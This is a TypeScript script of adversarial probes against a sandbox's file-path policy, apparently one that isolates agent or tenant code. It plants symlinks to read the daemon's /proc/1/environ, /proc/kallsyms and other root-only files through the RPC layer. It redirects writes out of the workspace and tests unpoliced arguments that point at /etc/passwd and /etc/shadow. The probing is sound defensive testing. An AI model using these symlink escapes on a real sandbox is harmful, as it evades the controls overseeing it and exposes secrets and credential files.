/**
 * Adversarial probes against decision #23's threat model.
 * Run from skeleton/runtime with the isolated daemon up.
 */
import { VsockExecutionEnv } from "./src/vsock-env.ts";
import { evaluate, isPathArgument } from "./src/path-policy.ts";

const WORK = "/workspace";
const env = new VsockExecutionEnv({ transport: "tcp://127.0.0.1:9090", cwd: WORK });

function head(s: string, n = 140) {
  return JSON.stringify(s.slice(0, n));
}

async function sh(cmd: string) {
  const r = await env.exec(cmd);
  return r.ok
    ? { code: r.value.exitCode, out: r.value.stdout, err: r.value.stderr }
    : { code: -1, out: "", err: r.error.message };
}

async function main() {
  console.log("=== A. daemon environ via a tenant-planted symlink ===");
  console.log("uid of tenant code:", (await sh("id -u")).out.trim());
  const direct = evaluate({ path: "/proc/1/environ" }, { roots: [WORK] });
  console.log("policy on direct /proc/1/environ:", direct ? "BLOCKED" : "allowed");
  console.log("tenant shell reading /proc/1/environ:", JSON.stringify(await sh("cat /proc/1/environ")));
  await sh(`ln -sfn /proc/1/environ ${WORK}/env-link`);
  const viaLink = evaluate({ path: `${WORK}/env-link` }, { roots: [WORK] });
  console.log("policy on /workspace/env-link:", viaLink ? "BLOCKED" : "ALLOWED");
  const readEnv = await env.readTextFile(`${WORK}/env-link`);
  console.log(
    "RPC read through the link:",
    readEnv.ok ? "OK -> " + head(readEnv.value.replace(/\0/g, " ")) : "err " + readEnv.error.code,
  );

  console.log("\n=== B. /proc/kallsyms: tenant vs RPC-as-root ===");
  console.log("tenant shell:", JSON.stringify((await sh("head -2 /proc/kallsyms")).out));
  await sh(`ln -sfn /proc/kallsyms ${WORK}/k-link`);
  const kall = await env.readTextLines(`${WORK}/k-link`, { maxLines: 2 });
  console.log("RPC via link:", kall.ok ? JSON.stringify(kall.value) : "err " + kall.error.code);

  console.log("\n=== C. root-only /proc files via link ===");
  for (const p of ["/proc/slabinfo", "/proc/vmallocinfo", "/proc/1/maps", "/proc/1/cmdline"]) {
    const tenant = await sh(`cat ${p} 2>&1 | head -c 60`);
    await sh(`ln -sfn ${p} ${WORK}/probe-link`);
    const rpc = await env.readTextFile(`${WORK}/probe-link`);
    console.log(
      `${p}\n   tenant: exit=${tenant.code} ${head(tenant.out || tenant.err, 60)}\n   RPC   : ${rpc.ok ? "OK " + head(rpc.value, 60) : "err " + rpc.error.code}`,
    );
  }

  console.log("\n=== D. write direction: policy allows a write that is never captured ===");
  await sh(`ln -sfn /tmp ${WORK}/out`);
  const w = evaluate({ path: `${WORK}/out/report.md` }, { roots: [WORK] });
  console.log("policy on /workspace/out/report.md:", w ? "BLOCKED" : "ALLOWED");
  const wrote = await env.writeFile(`${WORK}/out/report.md`, "the model's deliverable\n");
  console.log("write result:", wrote.ok ? "OK" : "err " + wrote.error.code);
  console.log(
    "where the bytes actually are:",
    JSON.stringify((await sh("ls -l /tmp/report.md; readlink -f /workspace/out/report.md")).out),
  );
  console.log(
    "on the workspace device?",
    JSON.stringify((await sh("find /workspace -xdev -name report.md | head")).out || "(none)"),
  );
  console.log("canonicalPath says:", JSON.stringify(await env.canonicalPath(`${WORK}/out/report.md`)));

  console.log("\n=== E. what the tenant learns about host layout ===");
  console.log((await sh("cat /proc/self/mountinfo")).out);

  console.log("\n=== F. argument-name convention gaps ===");
  for (const n of ["paths", "filePaths", "dir", "directory", "filename", "src", "dest", "target", "outputFile", "notebook_path", "Path", "pathToFile"]) {
    console.log(`  isPathArgument(${JSON.stringify(n)}) = ${isPathArgument(n)}`);
  }
  console.log("nested arg unpoliced:", evaluate({ edits: [{ path: "/etc/passwd", content: "x" }] }, { roots: [WORK] }) === undefined);
  console.log("array arg named paths unpoliced:", evaluate({ paths: ["/etc/shadow"] }, { roots: [WORK] }) === undefined);

  await sh(`rm -f ${WORK}/env-link ${WORK}/k-link ${WORK}/probe-link ${WORK}/out /tmp/report.md`);
  await env.cleanup();
}

main().catch((e) => {
  console.error("crashed:", e);
  process.exitCode = 1;
});
